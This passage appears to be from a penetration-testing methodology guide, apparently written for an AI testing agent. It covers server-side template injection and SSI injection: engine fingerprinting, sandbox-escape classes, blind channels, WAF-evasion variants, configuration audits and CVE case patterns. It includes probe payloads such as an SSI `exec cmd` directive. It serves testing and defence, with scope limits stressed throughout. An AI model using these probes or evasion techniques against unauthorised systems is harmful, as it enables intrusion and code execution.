| Design position | Jinja-like syntax (`{{ }}`, `{% %}`) executing against the JavaScript object model. `renderString` / `from_string`-equivalent APIs are the dangerous entry points when fed request data |
| Reachable graph | JavaScript prototype chains: `constructor` access from literals toward the `Function` constructor is the documented escape class, mirroring other JS engines. There is no built-in sandbox equivalent to Jinja2's; autoescaping addresses XSS, not SSTI |
| Trap | Syntax similarity to Jinja2 causes mis-fingerprinting. The `7*'7'` discriminator behaves per JavaScript coercion (numeric `49`), and error text is Node-flavoured — check both before naming the engine |

#### Smarty (PHP)

| Aspect | Documented behaviour |
|---|---|
| Distinguishing syntax | Single-brace tags `{ }`, `{* *}` comments, modifiers after `\|`, and (in legacy versions/configurations) `{php}` tags |
| Escape classes | Legacy `{php}` blocks (removed/disabled in modern Smarty lines — version decides), static class access syntax, and template functions that wrap PHP callables. Smarty's security mode (`$security` / `Smarty_Security`) restricts PHP functions, modifiers, and includes when enabled |
| Trap | Single braces collide with CSS and JSON in pages, producing noisy reflections. Confirm evaluation with an engine-specific construct (a modifier application such as a string filter) rather than arithmetic alone, since Smarty does not evaluate bare `{7*7}` the way testers expect |

#### Mako (Python)

| Aspect | Documented behaviour |
|---|---|
| Distinguishing syntax | `${ }` interpolation plus `<% %>` Python blocks and `%` control lines |
| Design position | Mako templates compile to Python modules; there is no sandbox. Confirmed injection is effectively direct Python execution, including access through context objects (the documented `self.module` / cache-object traversal family). Proof discipline is the restraint, as with ERB/EJS |
| Trap | `${ }` overlap with FreeMarker/Thymeleaf means Mako is routinely mislabelled as a Java engine. A Python-semantics discriminator (string repetition inside `${ }`, Python error wording) separates them |

#### Pebble (Java)

| Aspect | Documented behaviour |
|---|---|
| Distinguishing syntax | Jinja-like `{{ }}` / `{% %}` on a Java object model |
| Design position | More restrictive by default than Jinja2: method invocation on model objects is constrained, and strict-variables mode turns missing attributes into errors (which doubles as a fingerprint). Escape work concentrates on reachable model-object methods and engine extension points rather than class-graph enumeration |
| Trap | A Pebble error under strict variables can look like "input rejected, therefore safe". It proves evaluation is happening; continue fingerprinting |

### Error-based vs. blind SSTI — choosing the channel

| Channel | When it applies | Construction | Evidence standard |
|---|---|---|---|
| Reflected (direct) | Rendered output returns to the requester (page, preview, API field) | Arithmetic and discriminator probes read directly | Raw request/response pair showing the evaluated result |
| Error-based | Output is not reflected, but rendering errors are observable (error pages, bounce messages, log-view features, differing status codes) | Probes engineered so that true/false conditions produce error vs. clean render; engine-identifying exceptions read directly | Paired samples: the condition-true error and the condition-false clean response, plus baseline |
| Blind boolean (content) | A stored value renders somewhere observable only as changed/unchanged content (for example an admin list, a PDF whose text layer can be extracted) | Conditional expression selects between two marker strings | Both marker states captured from the real rendering artefact, not inferred |
| Blind timing | No content or error channel exists | Conditional heavy expression or minimal sleep; calibrate against baseline jitter with repeated samples | Baseline distribution, conditional samples, and the decision threshold; a single slow response is not evidence |
| Out-of-band | Engine and scope both permit a network callback, and no other channel exists | Payload triggers one callback carrying a unique marker token only | Callback log with the token; never encode extracted data in the callback |

Channel discipline: prefer the least noisy channel that proves the class. Timing and out-of-band work are last resorts, agreed in the proof ceiling, and stop at engine identification plus one benign identifier.

### Chaining SSTI onward — what the proof does and does not claim

| Chain step | Typical primitive (engine-dependent) | Proof-level use | What must not be claimed without demonstration |
|---|---|---|---|
| Evaluation → context read | Context/config objects in scope | One non-sensitive value | "Full config dump" — values not actually returned |
| Context read → file read | Engine file/include features, or host-language file APIs reached through the object graph | Reading a non-sensitive version/banner file where scope permits | Credential-file access that was not performed |
| Traversal → code execution | Execution-capable class/function reached per the engine tables above | One benign command (`id`, `whoami`, `hostname`) | Shell access, persistence, or lateral movement |
| Code execution → SSRF / internal access | The same execution primitive issuing a local request | Not part of standard proof; record as potential only | Any internal-service access not explicitly scoped and performed |
| Stored SSTI → privileged-context execution | Payload stored by a low-privilege user, rendered in an admin/email/PDF context running a richer configuration | Demonstrate rendering-context difference with markers | Admin-session compromise, which does not follow from rendering alone |

### Code-review sink inventory — finding SSTI before probing

When source or a white-box slice is available, search for the string-to-template boundary first; black-box probing then confirms only the reachable sinks. All API names below are documented in the respective projects' own documentation and in the OWASP cheat sheet.

| Language / engine | String-to-template APIs and features to grep | Data-safe counterpart to confirm instead |
|---|---|---|
| Python / Jinja2 | `from_string`, `render_template_string`, `Environment().from_string`, `jinja2.Template(` on a variable | `render_template` / `get_template` with a fixed name, values passed as context |
| Python / Mako | `Template(` constructed from a variable, `TemplateLookup` with runtime-supplied URIs | Lookup restricted to a fixed template directory, names allowlisted |
| PHP / Twig | `createTemplate`, `template_from_string`, `Environment::load` on user-chosen names | Fixed template names; `template_from_string` absent or unreachable from sandboxed templates (OWASP: never allow it there) |
| PHP / Smarty | `fetch('string:...')`-style string resources, `eval:` resources, display/fetch on concatenated source | File resources from a fixed directory only; string resources disabled |
| Java / FreeMarker | `new Template(` with a `StringReader` over request data, `?eval`, `?interpret` in shipped templates | Templates loaded via a loader restricted to approved files |
| Java / Velocity | `Velocity.evaluate`, `VelocityEngine.evaluate`, `mergeTemplate` on user-chosen paths | Fixed template names resolved inside a sandboxed resource loader |
| Java / Thymeleaf | `templateEngine.process(` with variable template names, view names built by concatenation in controllers, fragment selectors from request data | Static view names; user values only as model attributes |
| Ruby / ERB | `ERB.new(` on a variable, `result_with_hash` vs. direct `result` misuse | Fixed template strings from source files, values via binding variables |
| Node / EJS, Nunjucks, Handlebars | `ejs.render(` / `ejs.compile(` on variables, `nunjucks.renderString`, `Handlebars.compile(` on request data | Precompiled templates loaded at startup from trusted files; request data only in the context object |

Review questions per sink: (1) Can any byte of the template argument be influenced by a request, a stored field, a file upload, or a third-party feed? (2) Does any shipped template pass a value to a string-evaluating feature? (3) Can input choose the template name/path/include? A "yes" to any one is a candidate finding before any payload is sent.

### Second-order and cross-context SSTI — systematic coverage

| Pattern | How it works | Testing consequence |
|---|---|---|
| Stored-then-rendered | Input saved inertly (profile field, product name, address book entry) and rendered later by a template in another feature | Probe at write time, observe at every read/render surface; keep a map of write endpoint → render surfaces |
| Render-context upgrade | The same stored value renders in a low-privilege web view and later in an admin view, an email, or a PDF job running a richer context or a different engine configuration | The finding's severity is set by the richest context that renders it, not the context where it was entered |
| Double rendering | Output of one render pass becomes the template source of a second pass (report builders that re-render generated content, email systems that personalise an already-rendered body) | A value that is safely data-bound in pass one can be live source in pass two; test the artefact of pass one as the injection point |
| Import/include crossing | Input selects or supplies an included fragment (theme files, partial uploads, localisation files) | OWASP's third crossing: template selection is code selection. Test name/path inputs with traversal and with engine-syntax content, separately |
| Localisation and message-format rendering | Translation strings and notification format strings are templates in many frameworks and are sometimes editable by lower-privileged roles or supplied by locale files | Treat message-bundle editing rights as template-authoring rights in the authorization review |
| LLM-prompt templates (emerging surface) | OWASP's cheat sheet explicitly inventories prompts for large language models among template-rendering locations: prompt templates assembled from user input with engines such as Jinja2 inherit this entire class | Apply the same sink inventory to prompt-assembly code; the impact differs (model behaviour rather than host RCE in the pure case) but becomes host-level again wherever tool/function calling executes model output |

### Per-engine configuration audit — the settings that decide the finding

| Engine | Setting / feature | Safe posture (per vendor docs / OWASP) | What to record when it differs |
|---|---|---|---|
| Jinja2 | Environment class | `SandboxedEnvironment`, or `ImmutableSandboxedEnvironment` where mutation must also be blocked | Plain `Environment` rendering any user-influenced source |
| Jinja2 | `is_safe_attribute` / `unsafe()` markings | Dangerous methods decorated or overridden closed | Custom objects in context with unmarked side-effecting methods |
| Twig | Sandbox extension + `SecurityPolicy` | Enabled, own environment, strict allowlist of tags/filters/functions/methods/properties | Extension installed but not enabled; policy entries broader than the feature needs |
| Twig | `template_from_string` | Never allowed in sandboxed templates | Reachability from any user-influenced template |
| FreeMarker | `new_builtin_class_resolver` | `ALLOWS_NOTHING_RESOLVER` for untrusted templates (OWASP FAQ guidance; `SAFER_RESOLVER` is the weaker middle setting) | Unrestricted resolver, or the legacy default left in place |
| FreeMarker | `api_builtin_enabled` | Disabled (the modern default) | Explicitly enabled, which exposes `?api` object wrapping |
| FreeMarker | Object wrapper / member access | `SimpleObjectWrapper` or a whitelist member-access policy | Beans wrapper exposing arbitrary getters and class objects |
| FreeMarker | Template loader | Loads approved files only | String/classpath loaders reachable with user-chosen names |
| Velocity | Uberspector / class access | Secure uberspector-style restrictions; class-field access closed | Default introspection reaching `.class` on context objects |
| Thymeleaf | Restricted expression mode + version | Current 3.1.x with restrictions in force; no user input in view/fragment names | Older lines, or controllers concatenating input into view names regardless of version |
| Handlebars | Prototype access flags | `allowProtoPropertiesByDefault` / `allowProtoMethodsByDefault` left `false`; version at or beyond the 4.7.7 fix for CVE-2021-23369 | Either flag enabled, compat-mode compilation of untrusted templates |
| Smarty | Security mode | `Smarty_Security` enabled for user templates; `{php}` unavailable (modern lines) | Security mode off, PHP functions/modifiers broadly allowed |
| Any engine | Resource bounds | Rendering isolated with time/memory limits for user-authored templates | In-process rendering of user templates with no resource bound — engine docs warn sandboxes do not bound CPU/memory |

### Blind extraction budgeting — worked discipline

Blind SSTI tempts testers into bulk extraction. The budgeted alternative, agreed before the first oracle request:

| Budget item | Agreed value (example shape) | Rationale |
|---|---|---|
| Questions to answer | Engine name; one version indicator; one benign identifier | Proves the class and the reachable depth; nothing more is needed for the finding |
| Requests per question | Capped in advance (for example a few dozen boolean questions for an identifier) | Prevents open-ended character-by-character campaigns against production |
| Timing-probe amplitude | Smallest delay that separates cleanly from measured baseline jitter | Large sleeps are a self-inflicted denial of service |
| Stop trigger | Class proven, budget exhausted, or target latency degrades | Whichever comes first ends the blind phase; remaining impact is written as potential |

### Detection and defence — tester-side verification points

| Defence claim to verify | How to verify | Reality check |
|---|---|---|
| "Input is passed as data now" | Re-run the full probe matrix in every rendering context, including stored and second-pass paths | A fix on the web path that misses the email/PDF path is the most common partial remediation |
| "The sandbox is enabled" | Identify the exact environment/policy object in use; test the spelling matrix and filter-mediated access against it | Jinja2 `Environment` vs. `SandboxedEnvironment` and Twig sandbox-installed vs. sandbox-enabled are indistinguishable from marketing language alone |
| "Dangerous features are off" | Probe `?api` / `?new` (FreeMarker), string-template loading (Twig `template_from_string`, Jinja2 `from_string` call sites), and debug functions (`dump()`) | OWASP explicitly lists string-evaluating features as separate crossings; disabling concatenation while leaving `?eval`-style features reachable leaves the class open |
| "The WAF blocks template syntax" | Run the encoding/spelling variant table | WAF rules are a compensating layer; OWASP advises against denylist filtering of template syntax as a primary control because syntax differs per engine and context |
| "User templates run isolated" | Confirm process/container isolation, resource limits, no secrets in the render environment, restricted network | Engine documentation (Twig, Jinja2, FreeMarker alike) warns sandboxes do not bound CPU/memory; isolation is what bounds blast radius |

### Engine confusion pairs — the misidentifications that waste engagements

| Pair | Why they are confused | Decisive discriminator |
|---|---|---|
| Jinja2 vs. Twig | Identical delimiters and near-identical tag syntax (both descend from the same design lineage) | `{{7*'7'}}`: `7777777` (Jinja2/Python) vs. `49` (Twig/PHP); error wording and filter inventories confirm |
| Jinja2 vs. Nunjucks | Nunjucks deliberately mirrors Jinja syntax | Host-language semantics: JS coercion gives numeric results where Python repeats strings; Node-flavoured errors |
| Jinja2 vs. Pebble | Pebble deliberately mirrors Jinja syntax on Java | Java type errors, strict-variables behaviour, and Java object naming in errors |
| FreeMarker vs. Velocity | Both Java, both can show `${ }` | Directive grammar: `<#assign>` / `?builtin` (FreeMarker) vs. `#set` / `$reference` method style (Velocity); FreeMarker's strongly typed error phrasing |
| FreeMarker vs. Thymeleaf | Both Java, both use `${ }` | Thymeleaf appears inside HTML `th:` attributes and supports `__${...}__` preprocessing; FreeMarker templates are standalone `.ftl`-style documents with `<# >` directives |
| ERB vs. EJS | Identical `<% %>` / `<%= %>` tags | Language literals and runtime errors: Ruby (`nil`, Ruby exception classes) vs. JavaScript (`undefined`, V8/Node phrasing) |
| Mako vs. FreeMarker | Both use `${ }` | Python semantics and `<% %>` / `%`-line constructs (Mako) vs. Java semantics and `?builtin` constructs (FreeMarker) |
| SSTI vs. EL injection | Both evaluate expressions server-side (Java stacks especially) | EL injection (CWE-917: SpEL, OGNL, Jakarta EL) evaluates inside an expression evaluator without a full template document; error text names the EL implementation. The fix layer differs, so the report must name which one was proven |
| SSTI vs. client-side template injection | Browser frameworks (and older AngularJS sandbox-escape lore) evaluate `{{ }}` in the DOM | The evaluated result must appear in the server's raw response with JavaScript disabled or via a raw HTTP client; otherwise it is a client-side finding |

### Expression grammar anatomy — what a probe is actually testing

Understanding why a probe works prevents cargo-cult payload copying. Every SSTI probe exercises one of these grammar layers; when a probe fails, identify which layer refused it before changing the payload.

| Layer | What it is | Probe that exercises it | Typical refusal signal |
|---|---|---|---|
| Delimiter recognition | The engine deciding that a region of text is code at all | Bare arithmetic in the family's delimiters | Literal reflection: this layer never fired (wrong family, data-bound input, or second-pass rendering not yet reached) |
| Lexing / parsing | The expression grammar accepting the tokens | Malformed-syntax probe | Engine syntax error — paradoxically a positive fingerprint: something parsed the input as code |
| Name resolution | Variables, globals, and context lookup | Context-name probe; undefined-name probe | "Undefined variable" errors (FreeMarker, strict Pebble) vs. silent empty output (lenient modes) |
| Attribute / member access | Dot, bracket, getter, and filter-mediated access to object members | Harmless attribute read under each spelling | Sandbox refusal messages; the spelling matrix shows which access paths the policy covers |
| Invocation | Calling filters, functions, methods, builtins | Engine-specific builtin/filter probe | "Not callable" / policy errors distinguish a reachable-but-guarded object from an unreachable one |
| Type coercion | The host language's rules for mixed-type arithmetic | `7*'7'`, string-plus-number, division probes | The fingerprint layer: coercion rules are host-language fingerprints that are hard for an engine to disguise |
| Output conversion | How the result is stringified and escaped | Object-representation probe | `[object ...]`-style vs. Python `repr`-style vs. Java `toString`-style renderings are additional fingerprints |

### Chained-context case patterns (anonymised composites)

These composites distil patterns documented across the public write-ups and advisories cited in the sources; they are teaching patterns, not claims about a specific unnamed target.

| Pattern | Shape | Control that would have broken the chain |
|---|---|---|
| Contact-form-to-RCE (the CVE-2019-11581 shape) | Unauthenticated form field → concatenated into an email template → Velocity evaluation when the mail is composed → code execution as the application | Passing the field as a template variable; the form's public reachability made the missing binding critical |
| Page-creation EL injection (the CVE-2021-26084 shape) | Page-creation parameters → evaluated as OGNL inside Velocity templates → unauthenticated RCE; mass scanning followed disclosure within days | Expression allowlisting that actually covers the tag-attribute evaluation path; patching speed, given the observed scanning tempo |
| View-name preprocessing (the Thymeleaf shape) | Controller builds a view/fragment name from request input → `__${...}__` preprocessing evaluates SpringEL before template resolution → `T(...)` type access → command execution | Static view names; treating controller return values as code positions in review |
| Gateway route SpEL (the CVE-2022-22947 shape) | Management-plane route definitions accept expressions → SpEL evaluated when routes refresh → RCE on the gateway | Authenticated, tightly scoped management plane; expression-free route predicates for untrusted definers |
| Logic-less engine, unsafe options (the CVE-2021-23369 shape) | Untrusted template compiled by Handlebars with options that reopen prototype lookup → constructor-chain access → JS execution | Never compiling untrusted templates; keeping prototype-access flags at their restrictive defaults |

### Outdated and version-locked techniques — flagged, not deleted

Payload collections accumulate dead techniques. The following are retained in this skill only with their validity conditions attached; sending them without checking the condition wastes requests and misleads findings.

| Technique | Status | Condition that decides it |
|---|---|---|
| Twig `_self.env` registration chains | Version-locked | Documented against older Twig lines; modern Twig restricted this surface. Applicable only with version evidence pointing at a vulnerable line |
| Smarty `{php}` blocks | Outdated on modern Smarty | Removed/disabled in current lines; live only on legacy deployments or explicit legacy configuration |
| Hard-coded Jinja2 subclass indexes copied from public write-ups | Deployment-locked, effectively outdated on arrival | Indexes shift with Python version and installed packages; enumeration at proof time is the only valid form |
| AngularJS client-side sandbox escapes | Outdated and out of class | They concern a discontinued browser framework's client-side sandbox, not server-side engines; do not report them as SSTI |
| FreeMarker `?new` with the `Execute` utility assumed present | Condition-locked | Requires the resolver setting to permit it and the class to be reachable; modern safe configuration (`ALLOWS_NOTHING_RESOLVER`) closes it by design |

### Adversary grounding

SSTI is not a lab curiosity; it is a recurring initial-access and execution primitive in documented intrusions and critical product vulnerabilities.

- MITRE ATT&CK mapping: exploitation of a public-facing template surface maps to T1190 (Exploit Public-Facing Application, Initial Access); the resulting host-language or shell execution maps to T1059 (Command and Scripting Interpreter — notably T1059.006 Python, T1059.004 Unix Shell, and the Java/PHP interpreter contexts by deployment); follow-on file and configuration discovery maps to T1083 (File and Directory Discovery) and collection from the host to T1005 (Data from Local System). These mappings describe the class, not a claim that every SSTI reaches every technique.
- Product-vulnerability record: CVE-2019-11581 (Atlassian Jira, Velocity) gave unauthenticated RCE through an email-form template path under documented preconditions and was patched as critical in July 2019. CVE-2021-26084 (Atlassian Confluence, OGNL evaluation inside Velocity templates) was mass-scanned and exploited in the wild within days of disclosure in September 2021, per contemporaneous honeypot reporting (Bad Packets, reported by TechTarget) — an adjacent expression-language class that shares the Velocity rendering surface and the same "input evaluated as code" root cause (CWE-917 / CWE-1336 family). CVE-2022-22947 (Spring Cloud Gateway, SpEL injection via actuator route definitions) is the same root-cause family in a gateway, patched as critical. Handlebars CVE-2021-23369 shows the class reaching RCE even in a deliberately logic-less engine when untrusted templates are compiled with unsafe options.
- Pattern across the record: the exploited entry points are mundane features — contact forms, email composition, page-creation flows, route definitions — not exotic template editors. Vendor and incident reporting consistently shows scanning beginning within days of disclosure for internet-facing instances, which is why the feature checklist in this skill weights email, error-page, and stored-rendering paths as heavily as obvious template editors.
- Proven-in-the-wild vs. lab-only: unauthenticated RCE via Jira/Confluence-class flaws is proven in the wild. Fine-grained sandbox-escape chains against current, correctly configured sandboxed environments are predominantly researcher/lab results; report them with that provenance and do not inflate a lab chain into a claimed field capability.

### Distinguishing SSTI from neighbouring classes

| Observation | SSTI | Client-side template injection | Expression-language injection | Plain XSS reflection |
|---|---|---|---|---|
| Where evaluation happens | Server, before the response is sent | Browser, after page load | Server, inside an EL evaluator rather than a full template engine | Nowhere — input is printed, not evaluated |
| Raw response contains | The evaluated result (`49`) | The unevaluated expression | The evaluated result | The literal input |
| Arithmetic probe result | Evaluates | Evaluates only after JavaScript runs | Evaluates | Prints literally |
| Typical next step | Engine fingerprinting and object traversal | DOM-based analysis | EL-specific escape toward the same object model | Context/escaping analysis |
| Decisive test | Disable JavaScript or read the raw response body with `curl` | Same test separates it from SSTI | Error text names an EL implementation rather than a template engine | Probe with a non-template marker and confirm byte-identical reflection |

Misclassification matters: reporting browser-side evaluation as SSTI inflates severity, and reporting EL injection as generic SSTI sends the client to fix the wrong layer.

### Encoding and filter-evasion variants

When a WAF or input filter sits in front of a confirmed or suspected injection point, vary the encoding of the same probe before concluding the point is dead. Change one layer at a time.

| Variant | What changes | What it defeats | Risk / note |
|---|---|---|---|
| URL-encoding of delimiters | `{{` sent as percent-encoded bytes | Filters matching the raw request string while the framework decodes before rendering | Double-encoding usually fails; test single encoding first |
| Unicode homoglyphs in identifiers | Look-alike characters inside attribute or filter names | Keyword blocklists on exact ASCII names | Most engines reject non-ASCII identifiers; a success indicates unusual normalisation |
| Whitespace substitution | Tabs, newlines, or engine comment forms inside expressions | Signature rules expecting exact spacing | Engines differ in which whitespace they accept inside delimiters |
| Comment insertion | Engine comment syntax splitting a blocked keyword | Naive substring filters | Only works where the engine strips comments before parsing expressions |
| Concatenated names | Blocked attribute or filter name built from string pieces | Name-based blocklists | Requires string operations to survive the sandbox |
| Alternative delimiter configuration | Engines with configurable delimiters (some deployments change them) | Testers who only try the default syntax | Look for the custom delimiter in error messages or shipped templates |
| Case variation | Mixed-case filter, function, or tag names | Case-sensitive matchers in front of case-insensitive engines | Most engines are case-sensitive themselves; log which side normalised |
| Nested / double rendering | Payload placed where output is rendered a second time | First-pass data binding that looks safe | The second context (email, export, error page) is the real injection point |

### Engine version identification

Version changes which chains exist. Gather version evidence passively before attempting version-specific primitives.

| Source | What it reveals |
|---|---|
| Error pages and stack traces | Engine and framework versions, file paths, and package names in one shot |
| Static asset fingerprints | Framework version hints from shipped CSS/JS build artefacts |
| Behavioural differences | Features or restrictions introduced in a known release (expression restrictions, prototype protections, sandbox defaults) |
| Response headers and generator meta tags | Framework and sometimes engine version claims — treat as hints, not proof |
| Locally reproduced behaviour | Matching a target's exact error wording against local installs of candidate versions |

Record the version as "confirmed", "indicated", or "unknown" in the finding; chains proven against an indicated version should be described with that uncertainty.

### Impact calibration

| Demonstrated result | Honest severity framing |
|---|---|
| Arithmetic evaluation only, sandbox blocks all traversal | Injection confirmed; impact currently limited — report as high-risk design flaw with capped demonstrated impact |
| Non-sensitive context/config values readable | Information disclosure through SSTI; severity scales with what the context exposes |
| Traversal reaches dangerous classes but execution blocked by sandbox policy | Escape partially proven; report the exact step that failed and the policy that stopped it |
| Benign OS command executed | Full RCE demonstrated at proof level; typically critical |
| Injection only inside a privileged template-authoring feature with a working sandbox | Privilege/sandbox-policy issue; severity depends on who can reach the feature and what the policy permits |
| Blind evaluation with a reliable oracle | Class proven; data access is a matter of effort — rate on the sensitivity of what the oracle can reach, not on extraction speed |

### Severity worked examples — calibrating the same class across contexts

| Scenario | Demonstrated | Honest rating logic |
|---|---|---|
| Public name field, unsandboxed Jinja2, benign command executed | Full chain to RCE, unauthenticated | Critical: unauthenticated RCE is the ceiling case for this class (compare CVE-2019-11581's critical rating under similar reachability) |
| Public name field, Jinja2-family evaluation, sandbox refuses every tested traversal spelling | Evaluation plus harmless context read only | High-risk injection with capped demonstrated impact; the report names the sandbox as the capping control and lists the spellings tested, so the rating is auditable |
| Admin-only email template editor, no sandbox, RCE chain works | RCE, but only for template-authoring admins | Rate on the privilege delta: if template authors are already trusted as code authors, this may be accepted design; if support staff or tenant admins can author templates, it is a privilege-escalation finding |
| Tenant A's template editor in a multi-tenant product escapes into the host process | Cross-tenant potential via shared process | Critical-adjacent: one tenant's template reaching host execution breaks the tenant boundary for all tenants, even if only a benign command was run |
| Stored field renders only in a PDF generated monthly | Evaluation proven in the PDF artefact | Same class, slower channel: severity follows the rendering context's privileges, not the render schedule; note the detection difficulty honestly |
| Blind timing oracle only, engine identified, no identifier extracted within budget | Class indicated by calibrated timing | Report as confirmed-evaluation only if the calibration is statistically clean; otherwise report as suspected with the data shown and the budget that bounded it |

### Where SSTI hides: feature checklist

| Feature | Typical input | Rendering context to check |
|---|---|---|
| Display name / greeting | Profile name fields | Logged-in pages, emails, admin views of the user |
| Email template editor | Subject and body fields | The delivered email in a test mailbox |
| Invoice / receipt generator | Business name, line-item labels, notes | The generated PDF |
| Report builder | Report title, section headings | Exported HTML/PDF reports |
| CMS page or block editor | Page content with placeholder syntax | Published page and preview mode (preview often uses a weaker configuration) |
| Notification templates | Admin-defined message formats | Push, SMS, and in-app copies of the same message |
| Error and 404 pages | Reflected path or query parameter | The raw error response, including stack-trace modes |
| Search results page | The query itself in "results for X" | First response HTML before JavaScript runs |
| Webhook payload templates | Admin-defined body formats | The receiving test endpoint's captured body |
| Print / label formats | Shipping labels, badges, tickets | The print preview and the final rendered artefact |

## Tooling

| Tool | Use in this skill |
|---|---|
| Terminal (bash/zsh) with `curl` | Sending probes with exact control of encoding, capturing raw responses, diffing outputs between probe variants |
| Browser (manual) | Walking stored and second-order flows, checking rendered pages, previews, and downloaded PDFs/emails as a real user would see them |
| Burp Suite via Burp MCP | Replaying candidate requests, mutating one probe element at a time, comparing response lengths and timings for oracle work, and keeping raw request/response evidence |
| Burp Intruder-style automation (via the MCP bridge where available) | Small, controlled probe sets for fingerprinting across parameters; throttle and keep sets small — fingerprinting needs tens of requests, not thousands |
| Local template-engine sandboxes (your own lab installs of Jinja2, Twig, Freemarker, etc.) | Developing and validating a proof chain offline before sending it to the target, so target traffic stays minimal and deterministic |
| `python3` / language REPLs | Testing expression semantics and string behaviours locally to predict target responses |
| Test mailbox and PDF viewer | Observing email- and PDF-context rendering for second-order and off-page injection points |
| Diff tooling (`diff`, `grep`, response-length comparisons) | Separating real evaluation signals from page noise such as timestamps, CSRF tokens, and rotating content |

| Automated SSTI tooling (tplmap lineage and its maintained fork SSTImap) | Engine detection and chain scaffolding in a lab or explicitly approved scope slice | Documented behaviour: these tools fingerprint engines and can execute operating-system commands and file reads once a chain is found. That capability is exactly why they are never run at full aggression against production without explicit approval; use their detection-only posture first, curate the payload set, and verify every automated claim manually before reporting it |
| Interactsh-style out-of-band listener (self-hosted or approved instance) | Blind confirmation where no content/error channel exists | Marker tokens only; a callback proves evaluation, it is not a data channel |

Tooling notes:

- Build payloads locally first. A chain verified against a local install of the fingerprinted engine arrives at the target nearly finished, which reduces noise and the chance of accidental side effects.
- Keep a probe log: payload, endpoint, response summary, conclusion. Fingerprinting without a log degenerates into guessing.
- Beware response noise: strip dynamic elements (tokens, timestamps, ads) before diffing, or arithmetic markers will drown in false differences.
- Never run public automated SSTI scanners at full aggression against a production target without explicit scope approval; their payload sets include destructive and exfiltrative entries. Curate the subset you send.

## Deep dive: Server-Side Includes (SSI) injection

Server-Side Includes are the oldest member of this family: directives embedded in an HTML page that the **web server itself** evaluates while serving the page, before any application code or template engine runs. The processor is Apache `mod_include`, nginx's `ngx_http_ssi_module`, or the legacy IIS SSI handler — not the application. SSI injection (CWE-97; OWASP WSTG-INPV-08) exists when user input lands, unencoded, inside a page that one of those processors will parse: the server cannot distinguish a directive the page author wrote from a directive an attacker stored or reflected into the same document. The root cause is the same as SSTI — untrusted bytes crossing into a position the parser treats as code — but the parser, the syntax, the preconditions, and the realistic ceiling are all different, which is why this class gets its own procedure instead of borrowed SSTI payloads.

### The directive model

An SSI directive is an HTML-comment-shaped instruction:

```
<!--#directive attribute="value" -->
```

The parser scans the served page for the `<!--#` opener; everything outside a directive is inert text. The Apache `mod_include` directive set is the reference vocabulary:

| Directive | Form | What it does |
|---|---|---|
| `echo` | `<!--#echo var="DATE_LOCAL" -->` | Prints a variable: server variables (`DATE_LOCAL`, `DATE_GMT`, `LAST_MODIFIED`, `DOCUMENT_NAME`, `DOCUMENT_URI`, `DOCUMENT_PATH_INFO`, `QUERY_STRING_UNESCAPED`), CGI environment variables, or variables created with `set` |
| `exec` | `<!--#exec cmd="id" -->` | Runs a shell command and inserts its output. The `cgi` attribute form (`<!--#exec cgi="/path/script.cgi" -->`) inserts a CGI program's output instead. `cmd` is disabled when the server is configured with `IncludesNOEXEC` |
| `include` | `<!--#include virtual="/frag.html" -->` or `<!--#include file="frag.html" -->` | Inserts another resource. `virtual` takes a URL path relative to the document root (a target that resolves to a CGI program is executed); `file` takes a path relative to the current document's directory and may not contain `../` or be an absolute path |
| `set` | `<!--#set var="name" value="text" -->` | Assigns a page-local variable that later `echo` and `if` directives in the same page can use |
| `printenv` | `<!--#printenv -->` | Prints every variable in scope — server variables plus the CGI environment — as a list |
| `config` | `<!--#config timefmt="%Y-%m-%d" -->` | Sets the page's error message (`errmsg`), time format (`timefmt`), or size format (`sizefmt`) |
| `fsize` / `flastmod` | `<!--#fsize file="a.html" -->` | Prints a file's size or last-modified time (takes `file` or `virtual`) |
| `if` / `elif` / `else` / `endif` | `<!--#if expr="$DOCUMENT_URI = /probe" -->` | Apache 2.4 flow control over the server expression grammar: string and regex comparisons and file tests against server variables, selecting which page regions are served |

The other processors implement subsets, and the differences decide the ceiling of a finding:

- **nginx `ngx_http_ssi_module`** supports `block` / `endblock`, `echo` (with `var`, `default`, and `encoding` attributes), `include` (with `file`, `virtual`, `stub`, `wait`, and `set` attributes), `if` (a variable compared against a string or regex only), `config`, and `set`. Variables are named without the `$` sigil used in nginx configuration: `<!--# echo var="date_local" -->`. Critically, **nginx SSI has no `exec` command** — an nginx SSI finding caps at variable disclosure and include/subrequest behaviour unless another layer is chained.
- **Legacy IIS** maps `.stm` / `.shtm` / `.shtml` files to its SSI handler and supports a similar set (`include`, `echo`, `config`, `fsize`, `flastmod`, `exec`). The `exec` directive there is gated by the `SSIExecDisable` registry value and is disabled by default in supported IIS versions; treat IIS `exec` as a configuration question to verify, not an assumption.

### Where SSI is enabled

SSI only fires on pages the server is configured to parse. The configurations that create testable surface:

| Server | Enabling configuration | Parsed surface |
|---|---|---|
| Apache | `Options +Includes` (or `IncludesNOEXEC`) plus the `INCLUDES` output filter / `server-parsed` handler, conventionally bound to `.shtml` | `.shtml` pages under the enabled directories |
| Apache | `XBitHack on` (or `full`) | Any HTML file with the owner (or group) execute bit set — the extension no longer predicts the surface |
| nginx | `ssi on;` in the relevant `http` / `server` / `location` context, for content types in `ssi_types` (default `text/html`) | Any matching response in that context, including application-generated HTML proxied through nginx |
| IIS (legacy) | SSI handler mapping installed | `.stm` / `.shtm` / `.shtml` files |

Two consequences follow. First, the injection point must be a field whose value lands **in a parsed page**: a comment or guestbook entry written into a static `.shtml` page, a name reflected into a server-generated error page that is itself SSI-parsed, a CMS or wiki export written to `.shtml` files, a log or report viewer that assembles static HTML. The same field rendered by a modern application framework is not SSI surface, however template-like it looks. Second, nginx's model differs from Apache's: because `ssi on;` applies to response bodies in a location, input reflected by an application **behind** nginx can be parsed by nginx on the way out — the application never has to write static files for the class to exist.

### Detection

Work the ladder in order; each rung is evidence for the next, and the first two rungs are harmless.

1. **Establish the parsed surface.** Look for `.shtml` / `.stm` URLs, server fingerprints (Apache/nginx/IIS headers and error pages), and pages whose fragments (shared headers, footers, timestamps) suggest include assembly. Where the scope permits configuration review, `Options Includes`, `XBitHack`, and `ssi on;` are the direct answers.
2. **Confirm the characters survive.** The directive opener needs `<`, `!`, `#`, `=`, `"`, `-`, `>` to reach the parsed page unencoded (the WSTG character set for this test). If the application HTML-encodes `<` on output, the parser never sees a directive; record that as the control working, and check other rendering contexts (stored-then-exported paths especially) before closing the class.
3. **Echo probe (the fingerprint rung).** Submit the classic probe family into the candidate field and fetch the page it lands in:

   ```
   <!--#echo var="DATE_LOCAL" -->
   <!--#echo var="DOCUMENT_URI" -->
   <!--#printenv -->
   ```

